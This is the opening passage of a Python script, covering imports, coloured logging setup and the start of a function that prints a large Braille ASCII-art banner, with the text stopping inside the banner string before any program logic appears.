import hashlib
import requests
import time
import json
import os
import urllib.parse
from Crypto.Cipher import AES
import logging
import random
import cloudscraper
import colorama
from concurrent.futures import ThreadPoolExecutor
from threading import Lock
from datetime import datetime

colorama.init(autoreset=True)

class Colors:
    LIGHTGREEN_EX = colorama.Fore.LIGHTGREEN_EX
    WHITE = colorama.Fore.WHITE
    BLUE = colorama.Fore.BLUE
    GREEN = colorama.Fore.GREEN
    RED = colorama.Fore.RED
    YELLOW = colorama.Fore.YELLOW
    CYAN = colorama.Fore.CYAN
    LIGHTBLACK_EX = colorama.Fore.LIGHTBLACK_EX
    RESET = colorama.Style.RESET_ALL 

class ColoredFormatter(logging.Formatter):
    COLORS = {
        'DEBUG': colorama.Fore.BLUE,
        'INFO': colorama.Fore.GREEN,
        'WARNING': colorama.Fore.YELLOW,
        'ERROR': colorama.Fore.RED,
        'CRITICAL': colorama.Fore.RED + colorama.Back.WHITE,
        'ORANGE': '\033[38;5;214m',
        'PURPLE': '\033[95m',
        'CYAN': '\033[96m',
        'SUCCESS': '\033[92m',
        'FAIL': '\033[91m'
    }

    RESET = colorama.Style.RESET_ALL

    def format(self, record):
        levelname = record.levelname
        if levelname in self.COLORS:
            record.msg = f"{self.COLORS[levelname]}{record.msg}{self.RESET}"
        return super().format(record)


logger = logging.getLogger()
handler = logging.StreamHandler()
handler.setFormatter(ColoredFormatter())
logger.addHandler(handler)
logger.setLevel(logging.DEBUG)


logging.getLogger("urllib3").setLevel(logging.ERROR)
logging.getLogger("requests").setLevel(logging.ERROR)

def print_banner():
    banner = f"""
{Colors.CYAN}
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣟⣟⣟⣟⣟⢿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⢿⣟⣟⣟⣟⣿⣻⣟⣿⣿⢿⡿⣿⣻⢿⣿⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⡿⡿⣿⣻⣟⣿⣻⣻⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣺⣺⣺⣺⣺⢽⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣻⣽⡯⣟⡽⣿⣿⢿⣻⡿⣽⣺⢾⣯⣿⣽⣯⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣟⡿⡽⡽⡽⡽⣽⣻⣿⣿⣿
⣿⣯⣿⡿⣟⣿⢿⣿⢿⣟⣟⢿⣽⣿⣿⢿⣿⡿⣿⣿⢿⣿⡿⣿⣿⣻⣿⣷⣳⣳⣳⣝⣿⣽⣿⣽⣿⣟⣿⣿⢿⣿⡿⣿⣿⢿⣿⡿⣿⣿⢿⣿⡿⣿⣿⢿⣿⣽⣾⣾⣽⣯⣷⣟⡯⣟⡷⡿⣿⣻⣻⣽⣻⣽⣷⣿⣿⣟⣯⣿⣿⣻⣿⡿⣟⣿⡽⣗⡯⣗⡯⣯⡯⣟⣯⣷⣷⣷⡷⣯
⣿⡾⣷⡯⣷⢽⣻⡿⣿⢟⣾⡽⣷⣻⣿⣿⢿⣿⣿⢿⣿⣿⣿⣿⢿⣿⣻⣽⣾⣺⡺⣮⢿⣽⣿⣿⣻⣿⢿⣻⣿⣿⣿⣿⢿⣿⡿⣿⣿⢿⣿⣿⢿⣿⣿⣿⡿⣿⣿⢿⣿⣾⣯⣿⢿⣗⡯⡯⣗⣿⣺⣽⣿⣿⡿⣿⣽⣿⣿⡿⣿⡿⣟⣿⡿⣟⣽⡳⣯⡷⣟⡯⣟⣿⡿⣟⡿⣷⣿⣟
⣿⣿⣿⣽⣷⣯⣯⣟⡽⣯⢷⣻⣯⣿⣷⣿⣿⣿⢿⣿⣿⣷⣿⡿⣿⣿⣿⣿⣟⣗⡯⣯⣿⣿⣿⣻⣿⣿⣿⣿⣿⣷⣿⣻⣟⣯⢿⡯⣟⣯⡷⣿⢿⣿⣷⣿⣿⣿⢿⣿⣿⣯⣿⣿⢿⣿⢾⣝⢷⣿⣟⣿⣿⣷⣿⣿⣿⡿⣷⣿⣿⣿⣿⣟⣽⡷⣷⢿⢽⣺⡳⣯⣿⡿⣟⣯⣿⣽⣯⣿
⣯⣷⣿⣿⣟⣿⣟⣿⣽⣳⣿⣿⣿⣿⣻⣿⣽⣿⣿⡿⣷⣿⡿⣿⣿⣿⣾⣿⣻⣗⡯⣿⣻⣿⣻⣿⣿⣾⣿⣯⣿⡺⣞⡵⣗⡯⣗⡯⣟⢾⢽⣝⣟⣞⣷⣻⢿⣾⣿⣿⣷⣿⣿⣻⣿⣿⣟⣞⣿⡿⣿⡿⣷⣿⣿⣻⣽⣿⣿⣿⣟⣿⣾⣟⣷⣟⣯⣯⢟⣮⣻⣺⣿⣽⣟⡿⡿⣗⣿⣽
⣿⣿⢿⣯⣿⣿⡿⣿⣷⣻⣿⣟⣷⣿⣿⡿⣟⣯⣷⣿⣿⣿⣿⣿⣿⣾⣿⣟⣿⣞⣽⣻⣿⢿⣿⣿⣽⣿⢾⣳⣳⣯⡷⣿⣿⣻⣿⡻⡿⣿⡿⣷⡿⣷⣷⣯⣯⣯⣟⣯⣿⣯⣿⣿⡿⣯⣿⣞⣾⣿⣿⣿⣿⣿⣻⣿⣿⡿⣟⣷⣿⣿⣿⣻⣿⣿⣽⣾⢯⢷⣳⣗⡿⣷⣯⣿⣻⣟⣷⣟
⣿⡿⣿⣿⣿⣻⣿⣿⣿⣞⣿⣿⣿⢿⣻⣿⣿⣿⣿⣿⣿⣿⣾⣿⣾⣿⣷⣿⣿⢷⢽⣾⣿⣿⣿⣽⡿⡽⣽⢾⣝⡮⣯⣿⡷⣟⣾⣿⣿⣳⡿⣻⣯⢗⣗⡯⣟⢿⣽⣷⣿⣾⣿⡿⣿⣿⣿⢮⣿⣿⣯⣿⣷⣿⣿⣿⣻⣿⣿⣿⣿⣿⣽⣿⣿⣽⣿⡿⣿⣻⣽⡾⣽⣳⣗⣯⢿⡽⣯⣟
⣿⣿⣿⣿⣽⣿⣿⣷⣿⣷⣿⣿⣾⣿⣿⣿⣿⣻⣿⣯⣷⣿⣿⣽⣿⣽⣿⣯⣿⡿⡽⣿⣽⣿⣽⡿⣽⡽⣯⣳⣳⡻⡮⣿⣿⣽⣾⣽⣽⢾⣯⣿⢯⡻⡮⡯⣯⣟⣾⣾⣿⣽⣷⣿⣿⣿⣻⣯⣿⣷⣿⣿⣟⣯⣷⣿⣿⣿⣻⣯⣷⣿⣿⣿⣽⣿⣟⣿⣿⣿⣿⣿⡽⣞⣞⢾⣝⡯⣟⣽
⡿⣷⣿⣟⣿⣿⣾⣿⣷⣿⣿⣽⣿⡿⣟⣯⣿⣿⣟⣿⣿⢿⣻⣿⣻⣿⣯⣿⣿⣯⣟⣿⣿⣻⣯⣾⣿⣻⢾⡾⣞⡯⣟⣮⣟⡷⣷⢷⣟⣟⡿⣽⢽⡽⣯⢿⣳⣯⣷⣿⣟⣿⣻⡍⣟⢋⢋⢋⢛⢛⠫⠷⣟⣿⣿⣿⣟⣿⣿⣿⣿⢿⣿⣾⣿⣟⣿⣿⣿⣽⣾⣿⣿⣗⣽⣳⡳⣯⣻⣿
⣿⣿⡿⣟⣿⣽⢾⣳⣟⣷⣻⣟⣯⣿⣿⣿⣿⡿⣿⣟⣿⣿⣿⣿⣿⢿⣻⣯⣷⣿⢾⣿⣽⣿⣽⢷⣯⣿⣽⣻⣽⣟⣿⣳⡯⡿⣵⣻⣺⡳⡯⣯⢯⣯⣯⣿⣟⣿⣟⣿⢯⣿⡿⣧⢗⢐⢐⢐⠐⠄⠅⠅⣇⣿⣿⣟⣿⣿⣷⣿⡿⣿⣿⣯⣿⣿⢿⣻⣾⣿⣿⣿⣽⣿⣞⣮⣻⡺⣿⣻
⣿⣷⣿⡿⣿⣺⣯⣷⢷⡷⡷⡿⣽⢿⡿⣟⣿⣿⣿⡿⣿⣟⣯⣿⣾⣿⣿⣿⣟⣿⣻⣷⢿⣾⣟⣿⢷⣿⡾⣿⣽⣟⣿⢿⣾⣟⣗⣗⣗⣯⣻⣺⣿⣯⣿⣿⣻⣿⡿⣟⣿⣯⢿⣿⢱⣴⣴⣤⣥⣥⣅⣅⣗⢿⣿⡿⣿⣿⣾⣿⣿⣿⢿⣽⣿⡿⣿⣿⣿⡿⣿⣾⣿⡿⣗⣗⣗⣟⣿⣿
⡷⣿⣽⣽⡾⡿⡾⣿⣻⡽⣿⣽⣾⣽⣞⣯⣟⣿⣾⣿⣿⣿⣿⣿⡿⣿⣽⣾⣿⣽⣿⣽⡿⡷⣟⢯⢿⣷⣿⢿⣽⣿⣽⡿⣯⣿⢿⣟⣞⣞⣾⣿⣟⣿⣯⣿⣿⢿⣻⣿⣻⣾⣻⣿⢸⡿⠿⡿⣿⣻⣟⣿⣯⢺⣿⣿⣿⣯⣿⣾⣿⣾⣿⣿⣿⣿⣿⣿⣻⣿⣿⢿⣷⣿⣿⣳⣳⣽⣿⡿
⣻⣳⣳⣳⣿⣿⡿⡿⡿⣾⣗⡷⡽⣝⡯⡷⣿⣾⣺⣻⣽⣷⣿⣯⣿⣿⣽⣷⡿⡾⡝⡎⣫⡣⡣⡣⡣⡹⡾⣿⡿⣾⣯⣿⡿⣯⣿⢿⣗⣗⣿⣷⣿⣿⡿⣟⣿⡿⣿⣽⢷⣻⣿⣽⢸⢌⠬⡢⣂⡒⡪⣩⢹⢼⣿⣿⣷⣿⣿⣿⣻⣿⣟⣿⣷⣿⣷⣿⣿⣿⣻⣿⣿⢿⣿⣞⢾⣽⣿⣿
⣺⣺⣺⣿⣽⢾⣻⣟⡿⣯⢿⣯⢯⣗⢯⣻⣺⡺⡿⣿⣯⣟⣯⣿⡷⣿⢷⣿⣻⡯⡪⡪⡞⣷⢩⢣⠱⡱⣹⡵⣿⣟⣯⣷⣿⣿⣻⣿⣳⡽⣿⣻⣿⣽⣿⣿⡿⣿⣻⣽⣟⣿⣽⣿⢸⢼⣦⡷⡏⡛⡽⠟⢝⢼⣻⣞⣯⢿⡾⣿⢿⣟⣿⣿⢿⣽⣿⣯⣷⣿⣿⡿⣿⣿⣿⢾⣟⣿⣯⣿
⡺⡮⣿⣷⣻⡽⡿⣿⢯⣿⣻⣿⡳⡽⣽⡺⣮⢟⣽⡯⣷⣻⡿⣯⣿⣿⣻⣯⣿⣳⢱⢱⢸⢸⢰⢱⢱⢟⡯⣹⣌⣳⣟⣿⣯⣿⣯⣿⣯⣿⢿⣿⡿⣟⣿⣯⣿⣟⣿⣽⡿⣽⢾⣿⡪⡳⡐⣷⡐⡼⣬⣮⢎⡯⣟⡷⣿⣽⣾⣽⣫⡿⣽⣻⣿⣟⣯⣿⣿⣿⣻⣿⣿⣿⣾⣿⢿⣿⢿⣿
⢽⢽⢽⢿⣾⣻⣻⡽⣟⣷⣿⡳⣯⣻⢮⢯⡷⡿⣽⣯⣿⣯⣿⣿⣻⣾⣿⣽⣾⡺⡾⣻⢯⣮⡪⡪⡪⣳⢽⣳⣿⡾⣷⣻⣽⡾⣿⡾⣿⣾⡿⣿⣿⢿⣻⣽⣾⣻⣽⣷⢿⡯⣿⣽⡇⡗⢌⣷⢿⢹⣳⢸⢇⡇⣟⡾⣵⣳⢽⣺⣟⢿⢿⣟⣯⣿⣿⣿⡿⣾⣿⣿⣷⣿⣿⣽⣿⣿⣿⣿
⡽⣽⢽⡽⣽⣻⢿⢿⢿⣻⡵⣟⡾⣞⣿⢯⣟⣿⣿⡾⣷⣿⣽⣾⣿⣻⣾⣻⣞⣞⣞⣿⡽⣯⡗⡕⡕⣝⢽⢯⣳⢽⢹⢑⢻⢽⢿⣻⣿⡾⣿⡿⣾⢿⣿⣻⣽⣟⣯⡿⣽⢯⡷⣿⡇⡯⢸⢺⠛⢗⡯⡾⢨⢇⣟⡾⣵⣫⢟⣞⢾⣝⡯⣟⣿⣻⡿⣷⣿⣿⣿⢿⣾⣿⣽⣿⣟⣯⣷⣿
⣻⡽⡷⣟⣞⡾⡽⣽⢽⢾⡽⣟⣯⣿⣾⣿⢿⣿⣷⢿⡿⣷⣿⣯⣿⣻⣽⣷⣿⣻⡯⡷⣟⡷⣯⢪⡪⡪⡪⡣⡪⡪⡪⡪⡪⡏⣿⡿⣷⣿⢿⣻⣟⣿⣯⣿⣽⣯⢿⣽⣻⡽⣯⡿⣇⡏⡾⣺⢎⢸⡝⣯⢨⢢⢟⣿⣻⣷⣿⣾⣷⣷⣯⣷⣳⣻⣻⣟⡿⣻⣿⣿⡿⣿⣻⣿⢿⣿⣿⣿
⣷⣿⣽⣽⣺⢽⢽⡺⣯⣟⡿⣽⣿⣾⣷⣿⣿⡿⣾⡿⣿⣻⣷⡿⣯⣿⣯⣷⢟⣵⡳⡝⡮⡪⣗⣽⡎⡟⡎⡎⡎⡎⡎⡎⡎⡎⡎⣿⢿⣽⣿⣻⣯⣷⡿⣾⣻⢾⣻⢷⡿⣽⣗⣿⣗⢵⡏⡺⡟⡛⠷⣼⣷⢹⢽⣻⣯⢾⣿⣟⢾⣺⢷⣻⢿⣟⣿⣽⣿⣟⣽⣾⣿⣿⣿⣿⣿⣿⣯⣿
⣿⣽⣿⣿⢿⡽⡽⡽⣾⢽⣽⣿⣿⣽⣿⣟⣿⣿⣿⣽⣟⣿⣷⣿⡿⣯⣷⣟⢕⢗⢝⢜⢜⢌⢗⣗⢝⢜⢜⢜⢜⢜⢜⢜⢜⢜⢜⡺⣝⡾⣽⣿⣽⣷⣿⢿⣽⢿⣻⡯⣟⣷⣻⡾⣟⢼⣾⣮⣮⣮⣬⣦⣓⣽⢸⣿⣳⣿⣿⢯⣻⣺⢽⣺⡽⣞⣷⣻⣵⢿⢿⣻⣿⣷⣿⣷⣿⣷⣿⣿
⣾⣿⣿⣾⣿⣿⢽⢽⣺⣽⣿⣿⣽⣿⣟⣿⣿⣷⣿⣷⣿⣻⣾⣷⣿⣿⢷⡯⣳⢱⢱⢱⢱⢱⢱⢱⡵⡯⡟⣓⠣⡇⡇⡣⡣⡣⡣⡣⡳⣿⢽⣾⣷⡿⡾⣟⣾⡿⣯⢿⣻⣯⣷⣿⣿⢸⣿⣯⣿⣽⣿⣽⡿⣿⢸⣿⣾⣿⢯⣻⣺⣞⣯⢷⣻⣯⢿⣽⡾⣿⣿⣿⣿⣷⣿⣿⣯⣿⣿⣽
⣿⣿⣽⣿⣟⣿⣯⣟⣞⣾⣿⣽⣿⣟⣿⣿⣻⣾⣿⣯⣿⣿⣽⣾⣿⣾⡿⣯⣻⡜⡜⡜⡔⡕⡕⡏⡮⡾⣞⡗⡳⡸⡘⡜⡜⡜⡜⡜⣼⢯⣗⣿⣾⣻⣽⢿⣽⣽⣟⣿⣻⣽⣾⣷⣿⢼⣿⢿⣾⢷⣿⢾⡿⣿⢌⢟⡾⣽⣻⣺⣳⢷⣻⣻⣻⣾⣻⣳⣿⣿⣟⣿⣾⣿⢿⣾⣿⣿⣽⣿
⣷⣿⣿⣻⣿⣿⡷⣗⡷⣿⣿⢿⣻⣿⣿⣻⣿⣿⣟⣿⣯⣷⣿⡷⣟⣾⡿⣽⢾⡽⣪⢪⢪⢪⢪⢪⢪⢣⢣⢪⢪⢪⢪⢪⢪⢪⢪⣪⢾⣿⣟⣯⣷⡿⣯⡿⣾⢾⣗⣷⣟⣾⣟⣷⣿⡕⣿⣿⣻⣿⣽⡿⣿⢿⡇⡯⣟⣗⣗⢷⢽⣻⢾⣽⢾⣾⣾⣿⣿⣷⣿⣿⣿⣻⣿⣿⢿⣾⣿⡿
⣿⣿⣽⣿⣿⣾⣿⣗⣯⣿⣿⣿⣿⣿⣻⣿⣿⣽⣿⡿⣿⣿⣻⡿⡽⣷⡻⣯⣻⣽⣳⢽⡸⡸⡸⡸⡸⡘⡌⢆⢇⢇⢇⢇⢇⣗⡷⡽⣝⣷⡿⣿⣽⣫⣷⣿⣻⣽⣟⣾⣟⣾⡿⣯⣷⡏⣿⣯⣿⢷⣟⣿⣟⣿⡇⡯⣗⢷⢽⡽⣯⣿⣽⣿⣿⣿⣻⣽⣾⣿⣿⣽⣾⣿⣿⡿⣿⣿⣟⣿
⣿⣽⣿⣿⣽⣿⣽⣷⢯⣿⣿⣽⣿⣟⣿⣿⣽⣿⣟⣿⣿⡿⣿⣿⡮⣗⡯⣷⢳⣳⢯⣷⣳⢵⣱⣕⢵⢵⢵⣳⣳⢽⡽⣽⡽⣾⣝⢮⢮⢿⣝⢗⢕⣟⡷⣯⣿⣽⢿⢽⡪⣟⣿⣿⣻⣇⣿⣿⣽⣿⣻⣽⣿⣽⣗⢝⡽⡯⣿⣽⣿⣿⣽⣿⣾⣿⣿⣿⣿⣿⣽⣿⣿⢿⣻⣿⣿⣟⣿⣿
⣾⣿⣿⣽⣿⣟⣿⡿⣽⣿⣟⣿⣽⣿⣿⣟⣿⣟⣿⣿⣟⣿⣿⣟⣿⣮⣫⣾⣿⣿⣻⢾⣽⣻⣞⡾⣯⢿⣽⢾⡯⣟⣯⢷⣻⣗⡯⡯⣳⡻⡸⡸⣸⢾⣻⡿⣾⢯⢾⣗⣯⢿⣽⣾⣿⢧⣿⣯⣷⣿⣟⣿⡾⣟⣧⢣⢻⣽⣿⣿⣯⣿⣟⣿⣯⣿⣾⣿⣷⣿⣿⢿⣽⣿⣿⣿⣟⣿⣿⢿
⣿⢿⣾⣿⣟⣿⣿⣯⢷⣿⣿⣿⡿⣿⣷⣿⣿⣿⢿⣯⣿⣻⡷⣟⣯⢿⣻⣽⡿⣾⡿⣟⣞⣞⢾⡽⡯⣿⢽⡿⣽⣟⡮⣟⡗⡗⡝⡜⡮⣇⢇⣗⣿⣻⣟⡟⡕⣵⡽⣟⣾⡿⣟⣿⣾⣯⣺⣿⣽⣾⣿⣽⡿⣿⣿⢸⢸⣿⣿⣯⣿⣿⢿⣿⢿⣻⣿⣯⣿⢿⣾⣿⡿⣿⣻⣽⡿⣟⣿⣿
⣾⣿⣿⡿⣿⣟⣯⣿⣽⣿⣾⣿⢿⣿⣿⣽⣿⣾⣿⢿⡽⣳⢯⣻⣺⢽⣽⣺⢽⢯⢿⢿⣪⢺⢽⢽⢽⣺⠽⡫⢟⢚⢝⢔⢜⢜⢜⣜⢼⢮⣷⢿⣾⡻⡱⣕⡵⣯⣿⣻⡷⣿⡿⣟⣷⣷⢻⣽⣯⣷⣿⢷⣿⣿⡾⣇⢇⣿⣿⣟⣯⣿⢿⣻⢟⣟⡷⣻⣝⡯⣗⡿⣝⣗⣟⣾⣽⣯⣷⣯
⣿⣿⡿⣿⣿⣿⣿⣿⣾⣿⣽⣾⣿⣿⣯⣿⢿⢽⣳⣯⡿⣽⣯⣷⣻⣽⣾⡽⣯⡿⣯⢿⣇⢇⢯⢫⣃⢢⢑⢌⢆⢕⣕⢵⣳⡽⣾⡽⣟⢟⡽⡹⡪⣪⡺⡮⣟⣷⣿⡽⣯⢷⣿⣿⣿⣽⣺⣿⢿⣽⣾⣿⢿⣾⢿⣳⢱⢹⣗⡿⣽⣺⢽⣺⢽⢮⣯⣷⣷⡿⣟⣿⢿⣟⣿⢿⣽⣟⣯⣿
⣻⣽⣿⣿⣿⣾⣿⣾⣷⣿⣿⣿⢿⣻⣳⣽⣻⣻⣽⣾⣿⣟⣯⣟⣯⢯⡯⣟⡿⣿⢿⣿⣽⢜⡼⣫⢎⢎⢎⢪⠪⡚⠪⡛⡳⡻⡱⡹⡸⣱⢯⣺⢵⣳⣟⣿⢿⣻⡾⣯⢿⣽⡿⣷⣟⣷⢽⣟⣿⣟⣯⣿⢿⣻⣿⡇⣧⢣⢑⢟⣞⡾⣽⣾⢿⣻⣽⢿⣾⡿⣟⣿⡿⣿⣽⣿⣽⣿⣟⣿
⣿⣿⣿⣯⣷⣿⣿⣻⣟⣯⣿⢾⢯⣿⢾⡿⣻⢯⢷⣿⢿⣺⣳⡿⣞⣿⣻⡯⣿⣺⣻⡿⣪⢗⡽⡪⡎⢎⢕⢑⢑⢌⢕⢕⣕⢜⣜⣼⣸⡼⣗⣯⣿⣽⣾⣿⢿⣟⣿⢽⣻⣾⢿⣿⣽⢿⡽⣟⣯⣿⢿⣽⣿⢿⣷⡏⣾⢵⡱⡱⡹⣻⣿⣽⣿⣿⢿⢿⣻⣻⣟⣟⣿⣻⡽⡯⣿⢵⣟⣯
⣿⣿⣽⣿⡿⣿⣻⣿⣿⡿⣯⣿⣻⡽⡯⡯⣗⡯⣿⡿⡯⣷⣟⣿⣿⣿⡿⣿⡽⡟⣎⢯⡺⡕⡗⣕⡵⡵⡱⡱⡱⡱⣵⣻⡺⡯⣷⢷⡯⣟⣯⣷⡿⣷⡿⣾⣿⣟⣾⣻⣽⣿⣻⣷⢿⣻⡽⣭⢮⣮⡭⣭⣚⣝⠳⡻⣽⡯⣞⡮⡪⡪⡻⣯⢷⢿⡽⡯⡿⣽⣺⢵⣳⡳⡯⡯⣗⣟⣞⡮
⣿⣿⣟⣿⣿⣿⣿⣿⣷⢿⣻⣾⢯⢯⢯⢯⣗⡯⣿⣿⢯⢾⣗⠿⠷⠻⡛⢍⢆⢧⢳⢣⡫⡮⡺⡳⣹⢸⢘⠜⠜⢜⢖⣵⢿⡿⡽⡽⣽⡫⣞⣷⣿⡿⡯⡿⣞⣟⣮⡽⣳⣿⣯⢿⢽⣳⢽⣳⡻⡮⣗⡯⣞⣾⣽⢿⢩⢫⢣⢣⢣⢣⢣⢫⡻⣯⣯⣯⣿⣺⣺⡽⡮⡯⣯⣻⣺⡺⡮⡯
⣿⣿⡿⣟⣿⣾⣿⣾⣯⣻⣾⢯⣟⣽⢝⢗⠷⡹⡙⠍⢍⢂⠢⠡⠡⡑⡜⡜⣜⢵⡹⡜⡎⡧⡫⡞⡘⢌⢢⢡⢑⢄⢕⢌⢌⢍⢪⢑⢵⢕⢕⢍⢎⢎⢇⡳⡼⣞⣮⣟⣾⣻⢞⣝⢷⢽⢝⡮⣏⡯⣞⣮⣷⣟⢵⢕⡕⡕⡕⡕⡕⡕⡕⡕⡭⡝⣟⣯⢿⣻⢿⣻⣿⣿⣞⣞⡮⡯⡯⡯
⣿⣿⣿⣿⣿⣿⢿⣽⣾⠻⡙⢍⢑⠐⠕⢕⠑⠅⢅⢑⠐⠄⠅⢅⢕⢕⢕⢕⢕⢇⢇⢯⢪⡣⣣⡳⡳⡝⡜⣔⢵⡵⣵⣕⡧⣗⢧⢇⢿⣪⣮⢮⡮⣞⣗⣯⣿⣽⣾⢾⢳⢕⡯⡺⣝⢮⡳⣝⢞⣾⣯⢿⣳⣟⣷⣳⣕⢇⢇⣇⢇⡇⡇⢎⢎⢎⢎⢞⢽⣺⢽⢽⡺⣯⢿⣟⣯⡯⡯⡯
⣿⣿⣷⣿⣿⣽⣿⢏⠢⡱⡨⡂⠢⠡⡑⠄⢅⢑⠐⠄⠅⢅⢕⢵⢕⢕⢕⡕⣕⢧⡳⡹⡱⡹⡸⡸⣸⣸⣺⣺⣽⣽⣾⢾⣮⣭⣍⣙⢙⢑⢋⣿⣟⣿⣻⣽⡷⡟⡎⡮⣪⢳⢝⢽⣪⢳⢹⣞⣿⣻⣾⣻⣽⣻⡾⣯⣿⣽⣞⡮⡷⣝⣮⡪⡢⡣⡣⡣⡣⡫⣯⣯⡻⡮⣯⡻⣿⢿⣯⢯
⣿⣿⣽⣿⣽⡿⡃⠢⡑⢌⢎⢪⢈⠢⠨⡈⡂⢢⢡⢱⢹⢸⢨⢣⢣⢳⢱⢝⢎⢇⢇⢇⢇⢧⣣⣗⣗⣗⣷⣻⣾⣳⣟⣿⡽⣯⣿⣻⣷⣦⡂⣿⣟⣿⣻⢝⢕⢕⢕⢕⢕⢕⢕⢕⣵⡿⡛⠯⠯⢷⡻⣾⢽⢷⣻⣟⣾⢾⣽⡽⣝⣞⢮⣻⣜⢜⢜⢜⢜⢜⢜⢽⣯⣟⣮⣻⣺⢿⣿⣯
⣿⣿⣻⣿⢟⠐⢌⠢⡨⠢⡑⢕⢅⢅⢑⢐⢜⢜⢝⢜⢜⢔⢕⢕⢕⢕⢕⡵⣕⡵⣝⡮⡯⣗⣷⣳⣗⡿⣾⢷⣯⣷⢟⠳⢿⢻⡾⣯⣷⣿⢿⣟⡯⢏⢣⢣⢣⢣⢫⢪⢪⢪⣮⡾⡋⠢⠨⠨⡈⡂⠢⠩⠻⡯⣟⣾⢽⣟⡾⣯⣗⣗⣟⣞⣞⣧⡣⡣⡣⡣⡣⡣⡓⣟⣗⡷⡽⣽⣯⣷
⡿⣿⡿⢏⠢⡁⡃⠣⠪⠪⠨⠨⡪⡂⣢⢣⢣⢣⡳⣕⣗⣧⣳⣳⣳⢯⣟⣾⣳⣟⡷⡯⣟⣷⣳⡷⣟⣿⢽⠛⢅⠑⢄⢑⢔⠐⢌⠙⢷⡿⣿⢿⢈⢂⢂⢂⠢⠡⡁⡃⣷⢟⢋⠢⠨⠨⡈⡂⠢⠨⠨⠨⠨⡢⡩⡚⡛⠾⠽⡳⣷⣳⣳⡳⣵⡳⣻⡪⣎⡎⡎⡎⡎⡆⡳⡯⣻⢮⡿⣿
⣿⡟⠕⢅⢑⢐⠌⢎⢌⠌⢌⠢⡱⡕⡇⣇⢳⢱⣝⣞⣾⣺⣽⢾⡯⣟⡷⣷⢷⡯⣿⡽⣟⠾⡳⡛⡫⡨⡢⡑⡄⡑⡐⠄⢇⢱⠠⡑⡐⠹⠿⡟⡐⡐⡐⠄⢅⢑⢐⢐⢐⠐⠄⠅⢅⢑⠐⠌⠌⠌⠌⢌⠪⠢⠢⠢⠨⡈⡂⡂⡂⠳⣳⡝⣮⡺⣕⢯⢗⣟⢮⢮⡪⡪⡪⡺⣝⣗⣿⣿
⠫⡊⡪⡂⡂⠢⠡⡑⡐⡑⡴⡹⡱⡱⡱⡪⡮⡷⣷⣻⢾⡽⣾⢯⡿⣽⢯⡿⡽⡏⠣⡑⢄⢑⢐⢐⣗⡷⡵⡵⣵⣢⢨⠨⠨⠢⡑⠌⠌⢌⢂⢂⢂⠢⠨⡈⡂⡂⡂⡂⠢⠡⠡⡑⡐⠄⠅⠅⠅⢅⢑⠐⠅⠅⠅⢅⢑⢐⢐⠐⠌⢌⢺⣽⡶⣽⢼⣝⣗⡽⡽⣽⡪⣗⢕⢕⢵⢯⣿⣿
⠨⡂⡪⠢⠨⡈⡂⡂⡆⡎⡎⡎⣎⢞⡼⣽⣫⣿⢽⣞⣯⢿⡽⣯⢿⢽⡯⡟⡑⢌⠢⡈⡂⡂⡂⣪⢾⢽⢽⢽⣺⢮⡯⣯⡻⡦⣌⢌⢌⠢⡑⡐⢔⢅⢕⢐⢐⢐⠐⠌⠌⢌⢂⠢⠨⠨⠨⠨⡈⡂⠢⠡⠡⠡⡑⡐⡐⡐⠄⢅⢑⢐⢐⢽⡯⣟⣷⣫⡾⡽⣝⡮⣯⣻⢮⢇⢗⢿⣿⢽
⢈⢂⠪⡈⡂⡢⡒⢕⢌⡪⡺⣜⢮⡳⡯⣷⣻⢾⢽⢾⡽⣯⢿⢽⢯⢿⢉⠢⡈⠢⡑⡐⡐⡐⣐⢵⣻⢽⢽⡽⣞⣯⢯⣷⣻⢯⣟⣷⣐⢑⠐⢌⠢⠢⡑⢔⠐⠄⠅⢅⢑⠐⠄⠅⠅⠅⢅⢑⠐⠌⠌⠌⢌⢂⢂⢂⠢⡨⡨⡢⡣⡡⡡⡹⣽⣻⣞⣷⣻⢽⣳⣻⣺⣺⢯⢯⡪⡪⣟⣽
⠐⢄⢑⢔⢜⢜⢘⢜⡜⡮⣫⢮⣳⢯⣟⣗⡯⣯⢿⡽⣯⢯⡿⡽⡋⡂⠢⡑⢌⢂⢂⢂⢂⢢⢪⡯⣯⢟⣽⣞⣯⢾⣻⣞⡾⣯⢷⣻⣞⣦⣅⢕⢑⠕⢌⠢⡑⠅⢕⠐⠄⠅⠅⠅⢅⢑⠐⠄⠅⠅⢅⢑⢐⠐⢔⢜⢜⢜⢜⢌⢪⠨⡢⠪⢺⣳⣻⢾⡽⣯⢞⣞⣞⣞⡯⣟⡾⣸⢘⢾
⢨⢢⢱⢑⢕⢕⡕⡵⣝⢞⡮⡷⡽⣽⣺⣺⡽⣽⢯⢿⡽⡯⡟⢜⢔⢌⠢⡈⡂⡂⡂⡂⡂⢮⢯⢯⢷⣻⣳⣗⣯⣟⡷⣯⢿⡽⣯⢷⣻⣞⣾⡳⡐⡑⡑⡑⢌⠪⠢⡑⠅⠅⠅⢅⠑⠄⠅⠅⢅⢑⢐⠐⠄⢅⢑⢕⢕⢕⢕⢕⠕⠕⠌⢌⠸⣵⣻⣽⢽⡽⡽⣞⣾⣺⢽⣳⣻⢵⡣⡹
⢕⢕⢕⢕⡕⣇⢗⣝⢮⢯⢯⢯⣻⣺⣺⡵⣿⢽⢯⡿⡽⠩⡘⢔⠑⢄⢑⢐⢐⢐⢐⠐⢌⡺⣯⣻⢽⣳⣗⣿⣺⣗⡿⣽⢯⡿⡽⣯⢷⣻⣞⣽⡘⡌⡪⡪⡢⡑⡑⢌⢊⠪⡨⠢⠡⠡⠡⡑⡐⡐⠄⢅⢑⢐⢐⠑⢄⢑⠐⢄⢅⢅⠑⠄⢅⢳⢽⣞⣯⢿⢽⣳⣳⡽⣽⣳⢯⢯⡯⣎
